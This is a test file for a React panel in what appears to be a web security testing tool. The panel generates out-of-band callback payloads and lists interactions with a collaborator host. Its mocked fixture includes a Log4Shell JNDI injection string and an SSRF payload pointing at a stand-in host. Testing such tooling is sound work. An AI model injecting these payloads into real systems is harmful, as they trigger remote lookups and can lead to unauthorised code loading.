import { beforeEach, describe, expect, it, vi } from 'vitest'
import { fireEvent, render, screen, waitFor } from '@testing-library/react'
import { OastPanel } from '../Workbench/OastPanel'

const collaboratorApi = vi.hoisted(() => ({
  generateOastToken: vi.fn(),
  fetchOastInteractions: vi.fn(),
}))

vi.mock('../../api/endpoints/collaborator', () => collaboratorApi)

describe('OastPanel', () => {
  beforeEach(() => {
    vi.clearAllMocks()
    collaboratorApi.generateOastToken.mockResolvedValue({
      token: 'abc123',
      subdomain: 'abc123.collab.test',
      dns_payload: 'abc123.collab.test',
      http_payload: 'http://abc123.collab.test/',
      log4shell_payload: '${jndi:ldap://abc123.collab.test/a}',
      ssrf_payload: 'http://abc123.collab.test/',
      api_callback_url: 'http://127.0.0.1:8000/api/collaborator/callback/abc123',
    })
    collaboratorApi.fetchOastInteractions.mockResolvedValue([
      {
        id: 'hit-1',
        token: 'abc123',
        interaction_type: 'http',
        source_ip: '10.0.0.5',
        received_at: '2026-12-07T12:00:00Z',
        method: 'GET',
        url: 'http://abc123.collab.test/',
      },
    ])
  })

  it('generates payloads, inserts one and shows callbacks', async () => {
    const onUse = vi.fn()
    render(<OastPanel onUse={onUse} />)

    fireEvent.click(screen.getByText('Generate payload'))
    expect(await screen.findByText('abc123.collab.test · 0 interactions')).toBeInTheDocument()

    fireEvent.click(screen.getByTitle('Insert HTTP payload into the request'))
    expect(onUse).toHaveBeenCalledWith('http://abc123.collab.test/')

    await waitFor(() => {
      expect(collaboratorApi.fetchOastInteractions).toHaveBeenCalledWith('abc123')
      expect(screen.getByText('10.0.0.5')).toBeInTheDocument()
    })
    expect(screen.getAllByText('http://abc123.collab.test/').length).toBeGreaterThanOrEqual(2)
  })
})
